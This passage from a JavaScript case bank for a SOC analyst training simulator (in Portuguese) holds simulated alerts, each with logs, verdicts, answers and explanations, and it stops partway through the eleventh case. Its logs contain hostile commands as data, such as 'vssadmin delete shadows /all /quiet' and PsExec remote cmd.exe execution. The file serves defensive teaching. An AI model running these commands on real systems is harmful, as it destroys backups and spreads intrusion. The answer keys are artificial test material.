// ============================================================
// SOC SIM — Incident Case Bank
// 18 casos fixos cobrindo categorias comuns de SOC N1
// ============================================================

const CASES = [

// ---------------------------------------------------------------
// 1. PHISHING - True Positive (clean cut)
// ---------------------------------------------------------------
{
  id: "ALT-10231",
  title: "Suspicious Email Attachment Executed",
  severity: "high",
  category: "Phishing / Malware Delivery",
  source: "Email Gateway + EDR",
  timestamp: "2026-06-21 09:14:32",
  host: "WKS-FIN-0042",
  user: "j.almeida",
  status: "new",
  shortDesc: "Usuário do financeiro abriu anexo de email externo que disparou execução de processo suspeito.",
  rawLog: `[EmailGW] 2026-06-21T09:12:01Z msg_id=8f2a91 from=billing-support@invoice-secure-noreply.com to=j.almeida@empresa.com.br subject="Fatura Pendente #88213 - URGENTE" attachment=Fatura_88213.xlsm sha256=4e2f1a9c8b3d7e6f5a4b3c2d1e0f9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f spf=fail dkim=fail dmarc=fail
[EDR] 2026-06-21T09:14:32Z host=WKS-FIN-0042 user=j.almeida event=process_create parent=EXCEL.EXE child=wscript.exe cmdline="wscript.exe //B //E:jscript C:\\Users\\j.almeida\\AppData\\Local\\Temp\\update.js"
[EDR] 2026-06-21T09:14:35Z host=WKS-FIN-0042 event=network_connection process=wscript.exe dest_ip=185.220.101.47 dest_port=443 dest_country=RU
[EDR] 2026-06-21T09:14:40Z host=WKS-FIN-0042 event=file_write path="C:\\Users\\j.almeida\\AppData\\Roaming\\sysupd.exe"`,
  context: {
    "IP de Origem (email)": "203.0.113.55 (domínio recém-registrado, 4 dias)",
    "Hash do Anexo": "4e2f1a9c8b3d7e6f5a4b3c2d1e0f9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f",
    "VirusTotal": "38/70 engines detectam como Trojan.Downloader",
    "Usuário": "j.almeida — Analista Financeiro, sem histórico de incidentes",
    "IP de Destino (C2)": "185.220.101.47 — conhecido nó de saída TOR / infraestrutura maliciosa"
  },
  correctVerdict: "true_positive",
  correctAction: "Escalar para N2 / Isolar host",
  explanation: "Esse é um caso clássico de **comprometimento inicial via phishing com macro maliciosa**. Os indicadores se encaixam perfeitamente:\n\n• **SPF/DKIM/DMARC fail** — o email nem deveria ter passado, sinal de spoofing.\n• **Cadeia de processo anômala**: EXCEL.EXE gerando wscript.exe é um padrão clássico de macro maliciosa (T1204.002 - User Execution: Malicious File, e T1059.005 - JScript).\n• **Conexão de saída para IP TOR/malicioso** logo após a execução — beaconing inicial pra C2.\n• **Hash com alta detecção no VirusTotal** confirma malware conhecido.\n• **Persistência sendo criada** (arquivo gravado em AppData\\Roaming, local clássico de persistência).\n\nO playbook correto aqui é: **isolar o host imediatamente** (conter a ameaça), preservar evidências, e escalar pra N2/IR porque já houve execução e comunicação com C2 — não é mais só 'suspeita', é comprometimento confirmado.",
  mitre: ["T1566.001 - Phishing: Spearphishing Attachment", "T1204.002 - User Execution: Malicious File", "T1059.005 - Command and Scripting Interpreter: VBScript"],
  dica: "Regra de ouro pra N1: SPF/DKIM/DMARC fail + macro executando processo do sistema (wscript, powershell, cmd) = sinal vermelho quase certo. Sempre olhe a cadeia de processo pai-filho."
},

// ---------------------------------------------------------------
// 2. PHISHING - False Positive (legítimo mas parece suspeito)
// ---------------------------------------------------------------
{
  id: "ALT-10245",
  title: "External Sender with Failed SPF Check",
  severity: "medium",
  category: "Phishing / Email Security",
  source: "Email Gateway",
  timestamp: "2026-06-21 14:02:10",
  host: "WKS-MKT-0019",
  user: "c.rocha",
  status: "new",
  shortDesc: "Email externo com falha em SPF foi entregue para o time de marketing, contendo link.",
  rawLog: `[EmailGW] 2026-06-21T14:01:45Z msg_id=2c8f01 from=newsletter@mailchimp-campaigns.net to=c.rocha@empresa.com.br subject="Relatório de Performance - Campanha Q2" spf=fail dkim=pass dmarc=pass(quarantine_override=false) link_count=3
[EmailGW] 2026-06-21T14:01:46Z url_scan url="https://mandrillapp.com/track/click/ext-link-q2report" verdict=clean category=marketing_platform
[Proxy] 2026-06-21T14:02:10Z host=WKS-MKT-0019 user=c.rocha url=mandrillapp.com/track/click/ext-link-q2report action=allowed category=business`,
  context: {
    "Domínio remetente": "mailchimp-campaigns.net — subdomínio terceirizado legítimo da Mailchimp",
    "DKIM": "PASS — assinatura criptográfica válida",
    "DMARC": "PASS (com política de quarentena não aplicada por whitelist de marketing)",
    "URL Scan": "Limpo, categorizado como plataforma de marketing conhecida",
    "Usuário": "c.rocha — Time de Marketing, espera esse tipo de email rotineiramente"
  },
  correctVerdict: "false_positive",
  correctAction: "Fechar como falso positivo / Ajustar regra",
  explanation: "Apesar do **SPF fail**, esse é um **falso positivo**. Isso acontece bastante com plataformas de email marketing (Mailchimp, SendGrid, etc.) que enviam de infraestrutura terceirizada — o SPF do domínio original muitas vezes falha porque o envio não vem do domínio raiz, mas o **DKIM e DMARC passam**, que são validações mais confiáveis nesse cenário.\n\nPontos que confirmam legitimidade:\n• **DKIM PASS** — a mensagem foi criptograficamente assinada pelo domínio remetente real.\n• **URL Scan limpo** — o link foi escaneado e categorizado como plataforma de negócio conhecida.\n• **Contexto do usuário** — pessoa do marketing recebendo relatório de campanha é esperado, não é phishing direcionado.\n\n**Cuidado**: isso não significa ignorar SPF fail sempre. Aqui ele foi corroborado por DKIM/DMARC pass e contexto de negócio. Se fosse só SPF fail isolado, sem DKIM, seria caso pra investigar mais.",
  mitre: [],
  dica: "Não trate SPF fail isoladamente como veredito. Olhe a tríade SPF+DKIM+DMARC junto, e o contexto: o usuário esperava esse email? É plataforma conhecida? Isso evita 'alert fatigue' fechando falsos positivos certos."
},

// ---------------------------------------------------------------
// 3. BRUTE FORCE - True Positive
// ---------------------------------------------------------------
{
  id: "ALT-10298",
  title: "Multiple Failed Authentication Attempts - RDP",
  severity: "high",
  category: "Brute Force / Credential Access",
  source: "Windows Security Log / Firewall",
  timestamp: "2026-06-22 03:47:18",
  host: "SRV-DC-01",
  user: "administrator",
  status: "new",
  shortDesc: "Tentativas massivas de login via RDP contra o Domain Controller, vindas de IP externo.",
  rawLog: `[WinSec] 2026-06-22T03:41:02Z host=SRV-DC-01 EventID=4625 LogonType=10 TargetUser=administrator SourceIP=45.155.205.233 Status="0xC000006D"
[WinSec] 2026-06-22T03:41:05Z host=SRV-DC-01 EventID=4625 LogonType=10 TargetUser=admin SourceIP=45.155.205.233 Status="0xC000006D"
[WinSec] 2026-06-22T03:41:08Z host=SRV-DC-01 EventID=4625 LogonType=10 TargetUser=administrador SourceIP=45.155.205.233 Status="0xC000006D"
... (212 tentativas similares em 6 minutos, usuários variados) ...
[WinSec] 2026-06-22T03:47:15Z host=SRV-DC-01 EventID=4624 LogonType=10 TargetUser=administrator SourceIP=45.155.205.233 Status=SUCCESS
[Firewall] 2026-06-22T03:47:18Z src=45.155.205.233 dst=SRV-DC-01 port=3389 action=allowed (regra antiga, sem geo-block)`,
  context: {
    "IP de Origem": "45.155.205.233 — geolocalizado na Rússia, sem relação com filiais da empresa",
    "Tentativas em 6 minutos": "212 tentativas de login com usuários diferentes (admin, administrator, administrador, root...)",
    "Resultado final": "SUCESSO no login como 'administrator' após 212 tentativas",
    "Host afetado": "SRV-DC-01 — Domain Controller, ativo crítico",
    "Regra de Firewall": "RDP exposto à internet sem geo-blocking ou MFA"
  },
  correctVerdict: "true_positive",
  correctAction: "Escalar para N2 / Isolar host / Resposta a incidente",
  explanation: "Caso **crítico e confirmado** de comprometimento via força bruta:\n\n• **Volume e padrão**: 212 tentativas em 6 minutos com variações de 'administrator' é o padrão clássico de ataque automatizado de dicionário (T1110.001).\n• **LogonType=10** é login remoto via RDP — porta exposta direto à internet é uma falha grave de configuração.\n• **O ataque teve SUCESSO** — não é mais 'tentativa', é **comprometimento confirmado** da conta administrator em um Domain Controller, o ativo mais crítico da rede.\n\nIsso é o pior cenário possível pra um N1: força bruta bem-sucedida contra DC. Ação imediata: **isolar o host (se possível sem quebrar operação), forçar reset de senha da conta comprometida, revisar se houve movimento lateral, e escalar IMEDIATAMENTE pra N2/IR**. Esse é um caso que não espera — é P1.",
  mitre: ["T1110.001 - Brute Force: Password Guessing", "T1078 - Valid Accounts"],
  dica: "Quando você vê EventID 4625 repetido seguido de um 4624 (sucesso) no mesmo IP — pare tudo, isso é prioridade máxima. RDP exposto à internet sem MFA é uma das causas mais comuns de ransomware no mundo real."
},

// ---------------------------------------------------------------
// 4. BRUTE FORCE - False Positive (usuário esqueceu senha)
// ---------------------------------------------------------------
{
  id: "ALT-10301",
  title: "Multiple Failed Logins - VPN",
  severity: "medium",
  category: "Brute Force / Authentication",
  source: "VPN Gateway",
  timestamp: "2026-06-22 08:15:00",
  host: "VPN-GW-01",
  user: "r.tanaka",
  status: "new",
  shortDesc: "5 tentativas de login falhadas na VPN seguidas de sucesso, mesmo usuário e IP.",
  rawLog: `[VPN] 2026-06-22T08:12:01Z user=r.tanaka src_ip=187.45.102.18 (ISP residencial - São Paulo) status=FAILED reason=invalid_password
[VPN] 2026-06-22T08:12:34Z user=r.tanaka src_ip=187.45.102.18 status=FAILED reason=invalid_password
[VPN] 2026-06-22T08:13:02Z user=r.tanaka src_ip=187.45.102.18 status=FAILED reason=invalid_password
[VPN] 2026-06-22T08:13:40Z user=r.tanaka src_ip=187.45.102.18 status=FAILED reason=invalid_password
[VPN] 2026-06-22T08:14:15Z user=r.tanaka src_ip=187.45.102.18 status=FAILED reason=invalid_password
[VPN] 2026-06-22T08:15:00Z user=r.tanaka src_ip=187.45.102.18 status=SUCCESS mfa=passed`,
  context: {
    "IP de Origem": "187.45.102.18 — IP residencial em São Paulo, mesmo IP usado pelo usuário nas últimas semanas",
    "Tentativas": "5 falhas em 3 minutos, mesmo usuário, mesmo IP",
    "MFA": "Passou o segundo fator corretamente no login de sucesso",
    "Usuário": "r.tanaka — colaborador remoto, sem histórico de incidentes",
    "Horário": "08:15 — dentro do horário comercial normal do usuário"
  },
  correctVerdict: "false_positive",
  correctAction: "Fechar como falso positivo / Orientar usuário",
  explanation: "Esse é um **falso positivo típico**: usuário digitando a própria senha errada algumas vezes (esqueceu, trocou recentemente, autocomplete desatualizado) antes de acertar.\n\nO que diferencia isso de um ataque real:\n• **Mesmo IP em todas as tentativas** — um ataque de força bruta geralmente vem de IP único tentando *vários usuários*, ou de *múltiplos IPs* (botnet) tentando o mesmo usuário. Aqui é um usuário tentando a própria conta repetidamente.\n• **Volume baixo** (5 tentativas) — muito menor que um padrão de ataque automatizado (que tipicamente são dezenas/centenas em segundos).\n• **IP residencial conhecido**, consistente com o histórico do usuário.\n• **MFA validado com sucesso** no final — mesmo que a senha tivesse sido comprometida, o segundo fator segurou.\n\nAção: fechar o alerta como falso positivo, sem necessidade de escalar. Se quiser ser proativo, pode mandar uma mensagem amigável pro usuário perguntando se teve dificuldade pra logar.",
  mitre: [],
  dica: "A diferença entre 'usuário errando a senha' e 'ataque de força bruta' está no padrão: 1 usuário + 1 IP + poucas tentativas + IP histórico = normal. Múltiplos usuários OU múltiplos IPs + volume alto = ataque. Sempre compare com o baseline do usuário."
},

// ---------------------------------------------------------------
// 5. MALWARE - True Positive (ransomware behavior)
// ---------------------------------------------------------------
{
  id: "ALT-10330",
  title: "Mass File Encryption Behavior Detected",
  severity: "critical",
  category: "Malware / Ransomware",
  source: "EDR",
  timestamp: "2026-06-22 16:33:09",
  host: "SRV-FILES-02",
  user: "svc_backup",
  status: "new",
  shortDesc: "EDR detectou processo renomeando e modificando centenas de arquivos em sequência rápida no servidor de arquivos.",
  rawLog: `[EDR] 2026-06-22T16:33:09Z host=SRV-FILES-02 process=svchost32.exe (path anômalo: C:\\ProgramData\\svchost32.exe) event=mass_file_modify count=1847 ext_change=".docx->.locked,.xlsx->.locked,.pdf->.locked" rate="312 files/min"
[EDR] 2026-06-22T16:33:10Z host=SRV-FILES-02 event=file_create path="C:\\Shares\\Finance\\README_RECOVER_FILES.txt"
[EDR] 2026-06-22T16:33:11Z host=SRV-FILES-02 event=process_create process=svchost32.exe cmdline="vssadmin.exe delete shadows /all /quiet"
[EDR] 2026-06-22T16:33:15Z host=SRV-FILES-02 event=network_connection process=svchost32.exe dest_ip=91.243.85.12 dest_port=8443`,
  context: {
    "Taxa de modificação": "312 arquivos/minuto — muito acima de qualquer atividade humana ou backup normal",
    "Extensão criada": ".locked em todos os arquivos afetados",
    "Nota de resgate": "Arquivo README_RECOVER_FILES.txt criado nas pastas afetadas",
    "Comando suspeito": "vssadmin delete shadows — técnica clássica para impedir restauração via Shadow Copy",
    "Processo": "svchost32.exe rodando de C:\\ProgramData — local anômalo (svchost legítimo só roda de System32)"
  },
  correctVerdict: "true_positive",
  correctAction: "Isolar host IMEDIATAMENTE / Escalar P1 / Acionar IR",
  explanation: "Isso é um **ataque de ransomware ativo em andamento** — um dos cenários mais críticos que um SOC enfrenta:\n\n• **Criptografia em massa** com renomeio de extensão pra .locked é a assinatura clássica de ransomware (T1486).\n• **Exclusão de Shadow Copies via vssadmin** (T1490) é uma técnica deliberada para impedir que a vítima restaure backups locais — isso é comportamento 100% malicioso, nenhum software legítimo faz isso.\n• **Processo mascarado**: 'svchost32.exe' tentando se parecer com o svchost.exe legítimo do Windows, mas rodando de um caminho errado (ProgramData em vez de System32) — clássica técnica de masquerading (T1036).\n• **Nota de resgate** confirma 100% que é ransomware.\n\nAção: isso é **P1/crítico**. O host precisa ser **isolado da rede imediatamente** (não desligado — isolamento de rede preserva memória para forense) pra impedir que o ransomware se propague para outros compartilhamentos e servidores. Acione o playbook de resposta a incidente de ransomware: IR team, possível necessidade de desconectar segmentos de rede, e notificação à liderança.",
  mitre: ["T1486 - Data Encrypted for Impact", "T1490 - Inhibit System Recovery", "T1036 - Masquerading"],
  dica: "Em ransomware ativo, velocidade é tudo. A diferença entre isolar em 2 minutos vs 20 minutos pode ser a diferença entre 1 servidor afetado e toda a rede de arquivos criptografada. Nunca espere confirmação total — isole primeiro, investigue depois."
},

// ---------------------------------------------------------------
// 6. MALWARE - False Positive (ferramenta de TI legítima)
// ---------------------------------------------------------------
{
  id: "ALT-10342",
  title: "PowerShell Encoded Command Execution",
  severity: "medium",
  category: "Malware / Suspicious Script",
  source: "EDR",
  timestamp: "2026-06-22 22:00:05",
  host: "WKS-TI-0003",
  user: "svc_rmm",
  status: "new",
  shortDesc: "PowerShell executando comando codificado em Base64, padrão comumente associado a malware.",
  rawLog: `[EDR] 2026-06-22T22:00:05Z host=WKS-TI-0003 user=svc_rmm process=powershell.exe cmdline="powershell.exe -NoProfile -EncodedCommand JABwAHIAbwBnAHIAZQBzAHMAIAA9ACAARwBlAHQALQBQAHIAbwBjAGUAcwBz..." parent=AgentService.exe (NinjaRMM)
[EDR] 2026-06-22T22:00:06Z decoded_preview="$progress = Get-Process | Where-Object {$_.CPU -gt 80} | Select-Object Name, CPU, Id"
[EDR] 2026-06-22T22:00:07Z host=WKS-TI-0003 event=network_connection process=powershell.exe dest_ip=ninjarmm-relay.internal.empresa.com.br dest_port=443`,
  context: {
    "Processo pai": "AgentService.exe — identificado como NinjaRMM, ferramenta de RMM (Remote Monitoring) usada pelo time de TI da empresa",
    "Comando decodificado": "Script de coleta de processos com alto uso de CPU — rotina de monitoramento, não malicioso",
    "Destino de rede": "Endereço interno da própria infraestrutura de RMM da empresa",
    "Usuário": "svc_rmm — conta de serviço conhecida e documentada do time de TI",
    "Agendamento": "Execução às 22:00, dentro da janela de manutenção noturna documentada"
  },
  correctVerdict: "false_positive",
  correctAction: "Fechar como falso positivo / Criar exceção (allowlist)",
  explanation: "Apesar do EncodedCommand do PowerShell ser **um indicador comumente associado a malware** (T1027 - Obfuscated Files), nesse caso é uma **ferramenta de TI legítima**:\n\n• **Processo pai é o agente de RMM conhecido** (NinjaRMM) — ferramentas de gestão remota frequentemente usam PowerShell codificado para evitar problemas de escaping de caracteres em scripts complexos, não para ofuscar maliciosamente.\n• **Conteúdo decodificado é benigno** — uma rotina simples de monitoramento de processos com alto CPU, atividade típica de NOC/TI.\n• **Conexão de rede é para infraestrutura interna** da própria empresa, não para C2 externo.\n• **Horário e conta de serviço batem** com a janela de manutenção documentada.\n\nIsso é um excelente exemplo de por que você **sempre decodifica o EncodedCommand antes de classificar** — nunca julgue só pela presença da técnica, julgue pelo conteúdo e contexto. Ação recomendada: fechar como FP e, se esse alerta for recorrente, criar uma regra de allowlist para o processo pai AgentService.exe rodando como svc_rmm, para reduzir ruído futuro.",
  mitre: [],
  dica: "PowerShell -EncodedCommand SEMPRE merece decodificar o Base64 antes de decidir. Ferramentas de RMM legítimas (NinjaRMM, ConnectWise, Datto) usam isso o tempo todo de forma benigna. O contexto (processo pai, destino, conta) é o que separa malicioso de legítimo."
},

// ---------------------------------------------------------------
// 7. DATA EXFILTRATION - True Positive
// ---------------------------------------------------------------
{
  id: "ALT-10377",
  title: "Large Outbound Data Transfer to Unknown Cloud Storage",
  severity: "high",
  category: "Data Exfiltration",
  source: "DLP / Proxy / Firewall",
  timestamp: "2026-06-23 01:22:47",
  host: "WKS-VENDAS-0011",
  user: "p.cardoso",
  status: "new",
  shortDesc: "Transferência de 4.2GB de dados para serviço de armazenamento em nuvem não corporativo, fora do horário comercial.",
  rawLog: `[Proxy] 2026-06-23T01:15:02Z host=WKS-VENDAS-0011 user=p.cardoso url=mega.nz/upload action=allowed bytes_out=4200000000 duration=420s
[DLP] 2026-06-23T01:18:33Z host=WKS-VENDAS-0011 event=file_access path="C:\\Shares\\Comercial\\Base_Clientes_Completa_2026.xlsx" classification=confidential
[DLP] 2026-06-23T01:19:01Z host=WKS-VENDAS-0011 event=file_access path="C:\\Shares\\Comercial\\Contratos\\" file_count=340 classification=confidential
[ActiveDirectory] 2026-06-22T17:45:00Z event=hr_status user=p.cardoso status="Notice Period - Last Day: 2026-06-26"`,
  context: {
    "Volume transferido": "4.2 GB em 7 minutos para mega.nz (serviço de cloud storage pessoal)",
    "Horário": "01:22 da manhã — bem fora do expediente",
    "Arquivos acessados": "Base de clientes completa + 340 arquivos de contratos, classificados como confidenciais",
    "Status do usuário no RH": "Em aviso prévio, último dia em 4 dias",
    "Destino": "mega.nz — não é serviço de cloud corporativo aprovado (empresa usa SharePoint/OneDrive)"
  },
  correctVerdict: "true_positive",
  correctAction: "Escalar para N2 + RH + Jurídico / Bloquear acesso imediatamente",
  explanation: "Esse é um caso clássico e grave de **insider threat — exfiltração de dados por funcionário saindo da empresa**:\n\n• **Contexto de RH é o sinal mais forte aqui**: funcionário em aviso prévio, saindo em 4 dias, acessando e exportando a base de clientes completa e contratos é o padrão #1 de roubo de dados por insider (muito comum antes de ir para concorrente).\n• **Horário anômalo** (01:22 AM) sem justificativa de trabalho remoto noturno documentado.\n• **Volume e tipo de dado**: 4.2GB incluindo base de clientes e contratos confidenciais não é trabalho rotineiro, é coleta deliberada.\n• **Destino não corporativo**: mega.nz é serviço de armazenamento pessoal, não a ferramenta de cloud aprovada pela empresa — isso por si só já quebra política de uso aceitável.\n\nAção: isso precisa de resposta coordenada, não só técnica. **Bloquear o acesso do usuário imediatamente**, preservar evidências (logs, captura forense se possível), e escalar para **N2 + RH + Jurídico** simultaneamente, porque isso pode envolver violação contratual e ação legal, não só segurança da informação.",
  mitre: ["T1567.002 - Exfiltration to Cloud Storage", "T1530 - Data from Cloud Storage Object"],
  dica: "Insider threat é diferente de malware: o contexto de RH (demissão, aviso prévio, mudança de cargo) é tão importante quanto o log técnico. Sempre que SOC tiver acesso a esse tipo de contexto, cruze com a atividade técnica — é um dos sinais mais confiáveis de exfiltração intencional."
},

// ---------------------------------------------------------------
// 8. DATA EXFILTRATION - False Positive (backup legítimo)
// ---------------------------------------------------------------
{
  id: "ALT-10381",
  title: "Large Outbound Transfer to Cloud Storage",
  severity: "medium",
  category: "Data Exfiltration / Anomalous Transfer",
  source: "DLP / Proxy",
  timestamp: "2026-06-23 02:00:00",
  host: "SRV-BACKUP-01",
  user: "svc_backup_cloud",
  status: "new",
  shortDesc: "Transferência grande de dados para serviço de armazenamento em nuvem durante a madrugada.",
  rawLog: `[Proxy] 2026-06-23T02:00:00Z host=SRV-BACKUP-01 user=svc_backup_cloud url=backup.empresa-storage.azure.com action=allowed bytes_out=85000000000 duration=3600s
[Scheduler] 2026-06-23T02:00:00Z task="Nightly_Cloud_Backup_Job" status=running schedule="Daily 02:00"
[Proxy] 2026-06-23T03:00:01Z host=SRV-BACKUP-01 event=transfer_complete status=success checksum_verified=true`,
  context: {
    "Volume transferido": "85 GB — consistente com o volume médio histórico desse job (últimos 90 dias: 78-92GB)",
    "Destino": "backup.empresa-storage.azure.com — conta corporativa Azure, serviço de backup contratado e aprovado",
    "Usuário": "svc_backup_cloud — conta de serviço dedicada, documentada para esse job específico",
    "Agendamento": "Job 'Nightly_Cloud_Backup_Job' agendado para rodar diariamente às 02:00",
    "Resultado": "Transferência completa com verificação de checksum bem-sucedida"
  },
  correctVerdict: "false_positive",
  correctAction: "Fechar como falso positivo / Ajustar threshold de alerta",
  explanation: "Esse é um **falso positivo claro de job de backup automatizado**, e ilustra bem por que contexto operacional é essencial antes de classificar qualquer alerta de transferência de dados:\n\n• **Conta de serviço dedicada e documentada** (svc_backup_cloud) — não é uma conta de usuário comum fazendo algo fora do padrão.\n• **Destino é infraestrutura corporativa aprovada** (Azure, conta da própria empresa), não um serviço pessoal de terceiros.\n• **Volume consistente com o histórico** — 85GB está dentro da faixa normal (78-92GB) dos últimos 90 dias, não é um pico anômalo.\n• **Agendamento documentado** que bate exatamente com o horário do evento — é um job recorrente conhecido, não atividade ad-hoc.\n• **Verificação de integridade bem-sucedida** confirma que é uma operação legítima de backup, não uma cópia furtiva de dados.\n\nAção: fechar como FP. Se esse tipo de alerta dispara toda noite por causa do mesmo job, vale a pena trabalhar com o time de engenharia de detecção para **ajustar o threshold ou criar uma exceção** para esse job/conta específicos, reduzindo ruído sem perder visibilidade sobre outras transferências anômalas.",
  mitre: [],
  dica: "Antes de marcar qualquer transferência grande como suspeita, sempre verifique: (1) é conta de serviço ou conta de usuário? (2) o destino é infra corporativa aprovada? (3) existe agendamento/job documentado que explica o horário e volume? Esses 3 filtros eliminam a maioria dos FPs de exfiltração."
},

// ---------------------------------------------------------------
// 9. LATERAL MOVEMENT - True Positive
// ---------------------------------------------------------------
{
  id: "ALT-10405",
  title: "Suspicious Use of PsExec Across Multiple Hosts",
  severity: "critical",
  category: "Lateral Movement",
  source: "EDR / Windows Security Log",
  timestamp: "2026-06-23 11:05:00",
  host: "WKS-DEV-0027",
  user: "j.almeida",
  status: "new",
  shortDesc: "Mesma conta comprometida anteriormente (caso ALT-10231) agora usando PsExec para se mover entre 6 hosts diferentes na rede.",
  rawLog: `[EDR] 2026-06-23T11:05:00Z host=WKS-DEV-0027 user=j.almeida process=PSEXESVC.exe cmdline="psexec.exe \\\\SRV-APP-03 -u admin_local -p **** cmd.exe /c whoami"
[EDR] 2026-06-23T11:06:12Z host=SRV-APP-03 user=j.almeida process=PSEXESVC.exe event=remote_execution source_host=WKS-DEV-0027
[EDR] 2026-06-23T11:08:45Z host=SRV-APP-03 user=j.almeida process=PSEXESVC.exe cmdline="psexec.exe \\\\SRV-DB-01 -u admin_local -p **** cmd.exe"
[WinSec] 2026-06-23T11:09:01Z EventID=4648 (explicit credential logon) SourceHost=WKS-DEV-0027 TargetHost=SRV-APP-03,SRV-DB-01,SRV-WEB-02,SRV-WEB-03,SRV-FILES-01 count=5 distinct_hosts time_window="14 minutos"`,
  context: {
    "Conta envolvida": "j.almeida — mesma conta comprometida no caso ALT-10231 (phishing), 2 dias atrás",
    "Ferramenta usada": "PsExec — ferramenta legítima de admin do Sysinternals, mas muito abusada por atacantes (T1021.002)",
    "Hosts atingidos": "5 servidores diferentes em 14 minutos, incluindo banco de dados e servidores de aplicação",
    "Tipo de credencial": "admin_local — uso de credencial administrativa local em múltiplos hosts (credential reuse)",
    "Padrão temporal": "Movimento rápido e sequencial entre hosts, típico de reconhecimento ativo pós-comprometimento"
  },
  correctVerdict: "true_positive",
  correctAction: "Escalar P1 / Isolar TODOS os hosts envolvidos / Acionar IR completo",
  explanation: "Esse caso conecta diretamente com um incidente anterior — **e isso é uma habilidade fundamental de N1: correlacionar alertas ao longo do tempo, não tratar cada um isoladamente**.\n\n• **Mesma conta do caso de phishing (ALT-10231)** está agora se movendo lateralmente — isso confirma que o comprometimento inicial evoluiu para a fase de propagação na rede (kill chain: Initial Access → Lateral Movement).\n• **PsExec é uma ferramenta dual-use**: administradores usam legitimamente, mas atacantes abusam constantemente dela para movimento lateral porque ela usa protocolos administrativos nativos do Windows, dificultando detecção.\n• **Uso de credencial admin_local em 5 hosts diferentes em 14 minutos** é um padrão de **'credential reuse attack'** — se a senha local admin é a mesma em vários hosts (prática comum e perigosa), comprometer um permite comprometer todos.\n• **Velocidade e abrangência** (5 hosts incluindo banco de dados) sugerem reconhecimento automatizado ou ferramenta de movimento lateral (tipo Mimikatz + PsExec combo).\n\nAção: **P1 imediato**. Isso não é mais um host comprometido, é uma **invasão ativa em propagação pela rede**, incluindo servidor de banco de dados. Isolar TODOS os hosts envolvidos, resetar TODAS as credenciais administrativas locais reutilizadas, e acionar o time de resposta a incidentes completo — esse é o tipo de cenário que pode terminar em ransomware ou exfiltração massiva se não for contido rapidamente.",
  mitre: ["T1021.002 - Remote Services: SMB/Windows Admin Shares", "T1078.003 - Valid Accounts: Local Accounts", "T1570 - Lateral Tool Transfer"],
  dica: "Sempre verifique se o usuário ou host de um novo alerta apareceu em incidentes anteriores recentes. Muitos ataques reais são uma cadeia: phishing → execução → movimento lateral → exfiltração/ransomware. Um bom N1 conecta esses pontos em vez de tratar cada alerta como isolado."
},

// ---------------------------------------------------------------
// 10. PRIVILEGE ESCALATION - True Positive
// ---------------------------------------------------------------
{
  id: "ALT-10420",
  title: "User Added to Domain Admins Group",
  severity: "critical",
  category: "Privilege Escalation",
  source: "Active Directory / SIEM Correlation",
  timestamp: "2026-06-23 13:30:00",
  host: "SRV-DC-01",
  user: "t.ferreira",
  status: "new",
  shortDesc: "Conta de usuário comum foi adicionada ao grupo Domain Admins fora de qualquer processo de change management.",
  rawLog: `[ActiveDirectory] 2026-06-23T13:30:00Z EventID=4728 (member added to security-enabled global group) Group="Domain Admins" MemberAdded=t.ferreira AddedBy=t.ferreira
[ActiveDirectory] 2026-06-23T13:29:40Z EventID=4624 LogonType=3 user=t.ferreira SourceIP=10.0.12.88 (estação interna)
[ServiceDesk] query="Nenhum ticket de change management aberto relacionado a t.ferreira ou Domain Admins nas últimas 30 dias"
[ActiveDirectory] historical_role=t.ferreira role="Analista Jr. - Suporte Nível 1" (perfil padrão, sem privilégios administrativos)`,
  context: {
    "Ação realizada": "t.ferreira se auto-adicionou ao grupo Domain Admins",
    "Cargo real do usuário": "Analista Jr. de Suporte N1 — não deveria ter qualquer privilégio para modificar grupos do AD",
    "Processo de change": "Nenhum ticket ou aprovação encontrada para essa mudança",
    "Quem fez a alteração": "AddedBy=t.ferreira — ele mesmo executou a ação, o que é anômalo mesmo para administradores de fato",
    "Hipótese": "Possível exploração de vulnerabilidade de escalonamento de privilégio ou conta já comprometida sendo usada para auto-promoção"
  },
  correctVerdict: "true_positive",
  correctAction: "Escalar P1 / Remover do grupo imediatamente / Investigar como teve permissão",
  explanation: "Esse é um caso **crítico de escalonamento de privilégio não autorizado** (T1098.007 / T1484):\n\n• **Conta sem privilégio administrativo conseguindo se auto-adicionar ao grupo mais privilegiado do domínio** é, por si só, sinal de comprometimento ou exploração de falha de configuração (ex: delegação incorreta de permissões no AD, vulnerabilidade tipo ZeroLogon/PrintNightmare, ou abuso de ACL mal configurada).\n• **AddedBy = o próprio usuário** é extremamente anômalo — em operações legítimas, é outro administrador que adiciona alguém a um grupo privilegiado, não a própria pessoa.\n• **Ausência total de change management** confirma que isso não passou por nenhum processo formal de aprovação.\n• **Cargo do usuário (Suporte N1 Jr.)** é incompatível com qualquer necessidade legítima de acesso Domain Admin.\n\nEsse tipo de alerta deveria ser **tratado como prioridade máxima mesmo sem outros indicadores** — escalonamento para Domain Admins é, por definição, controle total do domínio. Ação: **remover imediatamente do grupo**, investigar a sessão (a conta de t.ferreira pode estar comprometida e sendo controlada por um atacante, ou pode haver uma falha de permissão sendo explorada — ambos exigem investigação forense urgente), e revisar todas as permissões delegadas no AD.",
  mitre: ["T1098.007 - Account Manipulation: Additional Local or Domain Groups", "T1484 - Domain or Tenant Policy Modification"],
  dica: "Alertas de mudança em grupos privilegiados (Domain Admins, Enterprise Admins, Schema Admins) merecem prioridade automática P1/crítica, independente de outros fatores. É um dos poucos tipos de evento onde 'verificar depois' não é aceitável — aja primeiro."
},

// ---------------------------------------------------------------
// 11. SUSPICIOUS LOGIN - True Positive (impossible travel)
// ---------------------------------------------------------------
{
  id: "ALT-10448",
  title: "Impossible Travel Detected - Successive Logins",
  severity: "high",
  category: "Account Compromise / Identity",
  source: "Identity Provider (Azure AD / Okta)",
  timestamp: "2026-06-23 15:10:00",
  host: "N/A (cloud login)",
  user: "m.santos",
  status: "new",
  shortDesc: "Login bem-sucedido em São Paulo seguido de outro login bem-sucedido na Holanda 22 minutos depois — fisicamente impossível.",
  rawLog: `[AzureAD] 2026-06-23T14:48:00Z SignInLog user=m.santos result=success location="São Paulo, BR" ip=189.45.67.12 app="Office365" device="Known device (corporate laptop)"
[AzureAD] 2026-06-23T15:10:00Z SignInLog user=m.santos result=success location="Amsterdam, NL" ip=146.70.158.22 app="Office365" device="Unknown device"
[AzureAD] risk_detection=impossible_travel distance_km=9870 time_elapsed_minutes=22 min_required_minutes=685`,
  context: {
    "Login 1": "São Paulo, BR — dispositivo corporativo conhecido",
    "Login 2": "Amsterdã, NL — dispositivo desconhecido, 22 minutos depois",
